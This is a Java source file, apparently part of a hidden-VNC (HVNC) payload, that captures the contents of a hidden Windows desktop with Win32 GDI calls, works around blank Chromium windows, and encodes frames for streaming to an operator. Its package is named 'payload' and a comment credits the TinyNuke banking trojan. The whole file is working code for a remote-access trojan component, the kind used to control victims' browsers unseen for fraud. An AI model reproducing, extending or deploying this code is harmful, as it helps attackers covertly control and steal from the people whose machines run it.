package dev.jbootstrap.payload.hvnc;

import java.awt.image.BufferedImage;
import java.awt.image.DataBufferInt;
import java.io.ByteArrayOutputStream;
import java.util.ArrayList;
import java.util.List;

import javax.imageio.IIOImage;
import javax.imageio.ImageIO;
import javax.imageio.ImageWriteParam;
import javax.imageio.ImageWriter;
import javax.imageio.stream.MemoryCacheImageOutputStream;

import com.sun.jna.Memory;
import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.User32;
import com.sun.jna.platform.win32.WinDef.DWORD;
import com.sun.jna.platform.win32.WinDef.HBITMAP;
import com.sun.jna.platform.win32.WinDef.HBRUSH;
import com.sun.jna.platform.win32.WinDef.HDC;
import com.sun.jna.platform.win32.WinDef.HWND;
import com.sun.jna.platform.win32.WinDef.RECT;
import com.sun.jna.platform.win32.WinGDI;
import com.sun.jna.platform.win32.WinGDI.BITMAPINFO;
import com.sun.jna.platform.win32.WinNT;

import dev.jbootstrap.payload.api.BootDiag;

/**
 * Capture of the bound hidden desktop.
 *
 * Chromium/GPU windows often make {@code PrintWindow} return an empty bitmap —
 * we try several blit paths and draw a titled placeholder when content is blank
 * so the stream is never a mysterious empty frame.
 */
public final class HiddenDesktopCapture {

    private static final int MAX_WINDOWS = 48;
    private static final int WS_EX_TOOLWINDOW = 0x00000080;
    private static final int SRCCOPY = 0x00CC0020;

  /** rgba = raw BGRA for @rdk Node encoder; jpeg may be null when not needed for legacy upload. */
    public record CapturedFrame(int width, int height, byte[] rgba, byte[] jpeg) {}

    private final HiddenDesktop desktop;
    private final int maxWidth;
    private final float quality;
    private int frameNo;
    /** window list is almost static between frames — refresh at 1.5s cadence */
    private List<HWND> cachedWindows;
    private long windowsCachedAtMs;
    /** per-hwnd "renders content" verdict, 5s TTL (GetDIBits probe is per-window per-frame otherwise) */
    private final java.util.Map<Long, Boolean> blankVerdict = new java.util.HashMap<>();
    private final java.util.Map<Long, Long> blankVerdictAt = new java.util.HashMap<>();

    public HiddenDesktopCapture(HiddenDesktop desktop, int maxWidth, float quality) {
        this.desktop = desktop;
        this.maxWidth = Math.max(800, Math.min(1600, maxWidth));
        this.quality = Math.min(0.85f, Math.max(0.50f, quality));
    }

    public CapturedFrame capture(boolean encodeJpeg) throws Exception {
        desktop.bindThread();
        int screenW = Math.max(1, desktop.width());
        int screenH = Math.max(1, desktop.height());

        int outW = screenW;
        int outH = screenH;
        if (screenW > maxWidth) {
            outW = maxWidth;
            outH = Math.max(1, (int) Math.round(screenH * (outW / (double) screenW)));
        }
        double scaleX = outW / (double) screenW;
        double scaleY = outH / (double) screenH;

        HDC hdc = User32.INSTANCE.GetDC(null);
        if (hdc == null) {
            throw new IllegalStateException("GetDC failed after SetThreadDesktop");
        }
        HDC hdcMem = Win32Extra.gdi().CreateCompatibleDC(hdc);
        HBITMAP hBmp = Win32Extra.gdi().CreateCompatibleBitmap(hdc, outW, outH);
        WinNT.HANDLE old = Win32Extra.gdi().SelectObject(hdcMem, hBmp);
        try {
            fill(hdcMem, outW, outH, 0x00303030);

            // 1) Full-desktop BitBlt (GDI apps / soft-rendered chrome)
            boolean deskBlit = blitDesktop(hdc, hdcMem, outW, outH, screenW, screenH);

            // 2) Per-window PrintWindow / BitBlt (TinyNuke) — fills GPU holes
            List<HWND> windows = windows();
            int painted = 0;
            int placeholders = 0;
            for (HWND hWnd : windows) {
                int r = paintWindowScaled(hWnd, hdc, hdcMem, scaleX, scaleY);
                if (r == 1) {
                    painted++;
                } else if (r == 2) {
                    placeholders++;
                }
            }

            frameNo++;
            if (frameNo == 1 || frameNo % 45 == 0) {
                BootDiag.log("hvnc capture#" + frameNo
                        + " deskBlit=" + deskBlit
                        + " hwnds=" + windows.size()
                        + " painted=" + painted
                        + " placeholder=" + placeholders
                        + " " + outW + "x" + outH);
            }

            BufferedImage img = null;
            byte[] rgba;
            if (encodeJpeg) {
                // legacy path needs the image for ImageIO anyway
                img = dibToImage(hdcMem, hBmp, outW, outH);
                rgba = toRgba(img);
            } else {
                // RDK path: single byte pass, no int[]/BufferedImage roundtrip
                rgba = dibToRgba(hdcMem, hBmp, outW, outH);
            }
            byte[] jpeg = encodeJpeg ? toJpeg(img) : null;
            return new CapturedFrame(outW, outH, rgba, jpeg);
        } finally {
            Win32Extra.gdi().SelectObject(hdcMem, old);
            Win32Extra.gdi().DeleteObject(hBmp);
            Win32Extra.gdi().DeleteDC(hdcMem);
            User32.INSTANCE.ReleaseDC(null, hdc);
        }
    }

    private boolean blitDesktop(HDC hdcSrc, HDC hdcDst, int outW, int outH, int screenW, int screenH) {
        try {
            if (outW == screenW && outH == screenH) {
                return Win32Extra.gdi().BitBlt(hdcDst, 0, 0, outW, outH, hdcSrc, 0, 0, SRCCOPY);
            }
            Win32Extra.gdi().SetStretchBltMode(hdcDst, Win32Extra.HALFTONE);
            return Win32Extra.gdi().StretchBlt(
                    hdcDst, 0, 0, outW, outH, hdcSrc, 0, 0, screenW, screenH, SRCCOPY);
        } catch (Throwable e) {
            return false;
        }
    }

    private void fill(HDC hdc, int w, int h, int colorRef) {
        RECT fill = new RECT();
        fill.left = 0;
        fill.top = 0;
        fill.right = w;
        fill.bottom = h;
        HBRUSH brush = Win32Extra.gdi().CreateSolidBrush(colorRef);
        Win32Extra.api().FillRect(hdc, fill, brush);
        Win32Extra.gdi().DeleteObject(brush);
        try {
            Win32Extra.api().PaintDesktop(hdc);
        } catch (Throwable ignored) {
            /* optional */
        }
    }

    private List<HWND> windows() {
        long now = System.currentTimeMillis();
        if (cachedWindows != null && now - windowsCachedAtMs < 1500) {
            return cachedWindows;
        }
        cachedWindows = collectWindows();
        windowsCachedAtMs = now;
        return cachedWindows;
    }

    private List<HWND> collectWindows() {
        // Z-order bottom → top: later paint wins. Skip the fullscreen synthetic desktop host
        // (opaque wallpaper layer) so real app HWNDs are not covered in the JPEG.
        List<HWND> ordered = new ArrayList<>(32);
        HWND tray = null;
        HWND current = copyHwnd(Win32Extra.api().GetTopWindow(null));
        if (current == null) {
            return ordered;
        }
        current = copyHwnd(Win32Extra.api().GetWindow(current, new DWORD(Win32Extra.GW_HWNDLAST)));
        while (current != null && ordered.size() < MAX_WINDOWS) {
            if (shouldPaint(current)) {
                String cls = windowClass(current);
                if (HiddenShell.TRAY_CLASS.equals(cls)) {
                    tray = current;
                } else if (!HiddenShell.DESK_CLASS.equals(cls)) {
                    ordered.add(current);
                }
            }
            current = copyHwnd(Win32Extra.api().GetWindow(current, new DWORD(Win32Extra.GW_HWNDPREV)));
        }
        if (tray != null) {
            ordered.add(tray);
        }
        return ordered;
    }

    private static String windowClass(HWND hWnd) {
        try {
            char[] cls = new char[64];
            int c = User32.INSTANCE.GetClassName(hWnd, cls, cls.length);
            if (c > 0) {
                return new String(cls, 0, c).trim();
            }
        } catch (Throwable ignored) {
            /* ignore */
        }
        return "";
    }

    /** JNA reuses the callback HWND object; keep a stable pointer copy. */
    private static HWND copyHwnd(HWND hWnd) {
        if (hWnd == null || hWnd.getPointer() == null) {
            return null;
        }
        long value = Pointer.nativeValue(hWnd.getPointer());
        if (value == 0) {
            return null;
        }
        return new HWND(Pointer.createConstant(value));
    }

    private boolean shouldPaint(HWND hWnd) {
        if (hWnd == null || !Win32Extra.api().IsWindowVisible(hWnd)) {
            return false;
        }
        try {
            if (Win32Extra.api().IsIconic(hWnd)) {
                return false;
            }
        } catch (Throwable ignored) {
            /* optional */
        }
        RECT rect = new RECT();
        if (!Win32Extra.api().GetWindowRect(hWnd, rect)) {
            return false;
        }
        int ww = rect.right - rect.left;
        int hh = rect.bottom - rect.top;
        if (ww < 16 || hh < 16) {
            return false;
        }
        int ex = Win32Extra.api().GetWindowLongW(hWnd, Win32Extra.GWL_EXSTYLE);
        // Menus (#32768) and modal bubbles (Chrome "Restore pages?", app
        // popups) are small top-level tool windows — the old <280x120 skip
        // hid them from the stream entirely. Only drop truly tiny tools.
        if ((ex & WS_EX_TOOLWINDOW) != 0 && ww < 64 && hh < 32) {
            return false;
        }
        return true;
    }

    /**
     * @return 0 = skipped, 1 = content painted, 2 = placeholder painted
     */
    private int paintWindowScaled(HWND hWnd, HDC hdc, HDC hdcScreen, double scaleX, double scaleY) {
        RECT rect = new RECT();
        if (!Win32Extra.api().GetWindowRect(hWnd, rect)) {
            return 0;
        }
        int ww = rect.right - rect.left;
        int hh = rect.bottom - rect.top;
        if (ww < 16 || hh < 16) {
            return 0;
        }

        int dx = (int) Math.round(rect.left * scaleX);
        int dy = (int) Math.round(rect.top * scaleY);
        int dw = Math.max(1, (int) Math.round(ww * scaleX));
        int dh = Math.max(1, (int) Math.round(hh * scaleY));

        HDC hdcWindow = Win32Extra.gdi().CreateCompatibleDC(hdc);
        HBITMAP hBmpWindow = Win32Extra.gdi().CreateCompatibleBitmap(hdc, ww, hh);
        if (hdcWindow == null || hBmpWindow == null) {
            if (hdcWindow != null) {
                Win32Extra.gdi().DeleteDC(hdcWindow);
            }
            if (hBmpWindow != null) {
                Win32Extra.gdi().DeleteObject(hBmpWindow);
            }
            return 0;
        }
        WinNT.HANDLE prev = Win32Extra.gdi().SelectObject(hdcWindow, hBmpWindow);
        try {
            boolean ok = tryCaptureWindow(hWnd, hdcWindow, ww, hh);
            if (ok && !looksBlankCached(hWnd, hdcWindow, hBmpWindow, ww, hh)) {
                stretchTo(hdcScreen, hdcWindow, dx, dy, dw, dh, ww, hh);
                return 1;
            }
            // Visible HWND but empty pixels (typical Chromium GPU) — draw frame + title
            drawPlaceholder(hdcScreen, dx, dy, dw, dh, windowLabel(hWnd));
            return 2;
        } finally {
            Win32Extra.gdi().SelectObject(hdcWindow, prev);
            Win32Extra.gdi().DeleteObject(hBmpWindow);
            Win32Extra.gdi().DeleteDC(hdcWindow);
        }
    }

    private boolean tryCaptureWindow(HWND hWnd, HDC hdcWindow, int ww, int hh) {
        // Prefer full content (DWM)
        if (Win32Extra.api().PrintWindow(hWnd, hdcWindow, Win32Extra.PW_RENDERFULLCONTENT)) {
            return true;
        }
        if (Win32Extra.api().PrintWindow(hWnd, hdcWindow, 0)) {
            return true;
        }
        HDC winDc = Win32Extra.api().GetWindowDC(hWnd);
        if (winDc != null) {
            try {
                if (Win32Extra.gdi().BitBlt(hdcWindow, 0, 0, ww, hh, winDc, 0, 0, SRCCOPY)) {
                    return true;
                }
            } finally {
                Win32Extra.api().ReleaseDC(hWnd, winDc);
            }
        }
        HDC clientDc = User32.INSTANCE.GetDC(hWnd);
        if (clientDc != null) {
            try {
                return Win32Extra.gdi().BitBlt(hdcWindow, 0, 0, ww, hh, clientDc, 0, 0, SRCCOPY);
            } finally {
                User32.INSTANCE.ReleaseDC(hWnd, clientDc);
            }
        }
        return false;
    }

    /** True if the bitmap is (almost) solid black/empty — Chromium PrintWindow failure mode. */
    private boolean looksBlankCached(HWND hWnd, HDC hdc, HBITMAP bmp, int w, int h) {
        long key = Pointer.nativeValue(hWnd.getPointer());
        long now = System.currentTimeMillis();
        Long at = blankVerdictAt.get(key);
        if (at != null && now - at < 5000) {
            Boolean v = blankVerdict.get(key);
            if (v != null) {
                return v;
            }
        }
        boolean v = looksBlank(hdc, bmp, w, h);
        blankVerdict.put(key, v);
        blankVerdictAt.put(key, now);
        return v;
    }

    private boolean looksBlank(HDC hdc, HBITMAP bmp, int w, int h) {
        try {
            int sampleW = Math.min(w, 64);
            int sampleH = Math.min(h, 64);
            int stride = ((sampleW * 3 + 3) / 4) * 4;
            BITMAPINFO bmi = new BITMAPINFO();
            bmi.bmiHeader.biSize = bmi.bmiHeader.size();
            bmi.bmiHeader.biWidth = sampleW;
            bmi.bmiHeader.biHeight = -sampleH;
            bmi.bmiHeader.biPlanes = 1;
            bmi.bmiHeader.biBitCount = 24;
            bmi.bmiHeader.biCompression = WinGDI.BI_RGB;
            Memory mem = new Memory((long) stride * sampleH);
            int lines = Win32Extra.gdi().GetDIBits(hdc, bmp, 0, sampleH, mem, bmi, WinGDI.DIB_RGB_COLORS);
            if (lines <= 0) {
                return true;
            }
            int nonBlack = 0;
            int checked = 0;
            for (int y = 0; y < sampleH; y += 4) {
                for (int x = 0; x < sampleW; x += 4) {
                    int i = y * stride + x * 3;
                    int b = mem.getByte(i) & 0xff;
                    int g = mem.getByte(i + 1) & 0xff;
                    int r = mem.getByte(i + 2) & 0xff;
                    checked++;
                    if (r > 18 || g > 18 || b > 18) {
                        nonBlack++;
                    }
                }
            }
            return checked > 0 && nonBlack * 20 < checked; // <5% non-black
        } catch (Throwable e) {
            return false;
        }
    }

    private void stretchTo(HDC dst, HDC src, int dx, int dy, int dw, int dh, int ww, int hh) {
        if (dw == ww && dh == hh) {
            Win32Extra.gdi().BitBlt(dst, dx, dy, dw, dh, src, 0, 0, SRCCOPY);
        } else {
            Win32Extra.gdi().SetStretchBltMode(dst, Win32Extra.HALFTONE);
            Win32Extra.gdi().StretchBlt(dst, dx, dy, dw, dh, src, 0, 0, ww, hh, SRCCOPY);
        }
    }

    private void drawPlaceholder(HDC hdc, int x, int y, int w, int h, String label) {
        RECT r = new RECT();
        r.left = x;
        r.top = y;
        r.right = x + w;
        r.bottom = y + h;
        HBRUSH body = Win32Extra.gdi().CreateSolidBrush(0x00404040);
        Win32Extra.api().FillRect(hdc, r, body);
        Win32Extra.gdi().DeleteObject(body);
        RECT title = new RECT();
        title.left = x;
        title.top = y;
        title.right = x + w;
        title.bottom = y + Math.min(28, h);
        HBRUSH bar = Win32Extra.gdi().CreateSolidBrush(0x00785632);
        Win32Extra.api().FillRect(hdc, title, bar);
        Win32Extra.gdi().DeleteObject(bar);
        try {
            String text = label == null || label.isBlank() ? "Window" : label;
            if (text.length() > 48) {
                text = text.substring(0, 48);
            }
            Win32Extra.api().DrawTextW(hdc, text, text.length(), title, 0x00000025); // DT_LEFT|DT_VCENTER|DT_SINGLELINE
        } catch (Throwable ignored) {
            /* DrawText optional */
        }
    }

    private String windowLabel(HWND hWnd) {
        try {
            char[] title = new char[128];
            int n = User32.INSTANCE.GetWindowText(hWnd, title, title.length);
            if (n > 0) {
                return new String(title, 0, n);
            }
            char[] cls = new char[64];
            int c = User32.INSTANCE.GetClassName(hWnd, cls, cls.length);
            if (c > 0) {
                return new String(cls, 0, c);
            }
        } catch (Throwable ignored) {
            /* ignore */
        }
        return "HWND";
    }

    private static BufferedImage dibToImage(HDC hdc, HBITMAP hBitmap, int w, int h) {
        int stride = ((w * 3 + 3) / 4) * 4;
        BITMAPINFO bmi = new BITMAPINFO();
        bmi.bmiHeader.biSize = bmi.bmiHeader.size();
        bmi.bmiHeader.biWidth = w;
        bmi.bmiHeader.biHeight = -h;
        bmi.bmiHeader.biPlanes = 1;
        bmi.bmiHeader.biBitCount = 24;
        bmi.bmiHeader.biCompression = WinGDI.BI_RGB;
        bmi.bmiHeader.biSizeImage = stride * h;
        Memory mem = new Memory((long) stride * h);
        int lines = Win32Extra.gdi().GetDIBits(hdc, hBitmap, 0, h, mem, bmi, WinGDI.DIB_RGB_COLORS);
        if (lines == 0) {
            throw new IllegalStateException("GetDIBits failed");
        }
        BufferedImage image = new BufferedImage(w, h, BufferedImage.TYPE_INT_RGB);
        int[] pixels = ((DataBufferInt) image.getRaster().getDataBuffer()).getData();
        byte[] row = new byte[stride];
        for (int y = 0; y < h; y++) {
            mem.read((long) y * stride, row, 0, stride);
            int off = y * w;
            for (int x = 0; x < w; x++) {
                int i = x * 3;
                int b = row[i] & 0xff;
                int g = row[i + 1] & 0xff;
                int r = row[i + 2] & 0xff;
                pixels[off + x] = (r << 16) | (g << 8) | b;
            }
        }
        return image;
    }

    /**
     * Fast path for the RDK stream: DIB bytes -> RGBA in one pass, without
     * BufferedImage + int[] roundtrip (two ~w*h loops less per frame).
     * DIB rows are 24bpp BGR, top-down (biHeight negative above).
     */
    private static byte[] dibToRgba(HDC hdc, HBITMAP hBitmap, int w, int h) {
        int stride = ((w * 3 + 3) / 4) * 4;
        BITMAPINFO bmi = new BITMAPINFO();
        bmi.bmiHeader.biSize = bmi.bmiHeader.size();
        bmi.bmiHeader.biWidth = w;
        bmi.bmiHeader.biHeight = -h;
        bmi.bmiHeader.biPlanes = 1;
        bmi.bmiHeader.biBitCount = 24;
        bmi.bmiHeader.biCompression = WinGDI.BI_RGB;
        bmi.bmiHeader.biSizeImage = stride * h;
        Memory mem = new Memory((long) stride * h);
        int lines = Win32Extra.gdi().GetDIBits(hdc, hBitmap, 0, h, mem, bmi, WinGDI.DIB_RGB_COLORS);
        if (lines == 0) {
            throw new IllegalStateException("GetDIBits failed");
        }
        byte[] src = new byte[stride * h];
        mem.read(0, src, 0, src.length);
        byte[] out = new byte[w * h * 4];
        int o = 0;
        for (int y = 0; y < h; y++) {
            int rowOff = y * stride;
            for (int x = 0; x < w; x++) {
                int i = rowOff + x * 3;
                out[o++] = src[i + 2];      // R
                out[o++] = src[i + 1];      // G
                out[o++] = src[i];          // B
                out[o++] = (byte) 0xff;     // A
            }
        }
        return out;
    }

    private static byte[] toRgba(BufferedImage image) {
        int w = image.getWidth();
        int h = image.getHeight();
        int[] pixels = ((DataBufferInt) image.getRaster().getDataBuffer()).getData();
        byte[] out = new byte[w * h * 4];
        int o = 0;
        // TYPE_INT_RGB packs 0xRRGGBB — emit real RGBA order (R first), not BGRA.
        // The bridge declares pixelFormat "RGBA"; swapped channels previously
        // inverted red/blue in the stream.
        for (int p : pixels) {
            out[o++] = (byte) ((p >> 16) & 0xff); // R
            out[o++] = (byte) ((p >> 8) & 0xff);  // G
            out[o++] = (byte) (p & 0xff);         // B
            out[o++] = (byte) 0xff;               // A
        }
        return out;
    }

    private byte[] toJpeg(BufferedImage image) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream(96 * 1024);
        ImageWriter writer = ImageIO.getImageWritersByFormatName("jpg").next();
        ImageWriteParam param = writer.getDefaultWriteParam();
        if (param.canWriteCompressed()) {
            param.setCompressionMode(ImageWriteParam.MODE_EXPLICIT);
            param.setCompressionQuality(quality);
        }
        try (MemoryCacheImageOutputStream ios = new MemoryCacheImageOutputStream(bos)) {
            writer.setOutput(ios);
            writer.write(null, new IIOImage(image, null, null), param);
        } finally {
            writer.dispose();
        }
        return bos.toByteArray();
    }
}
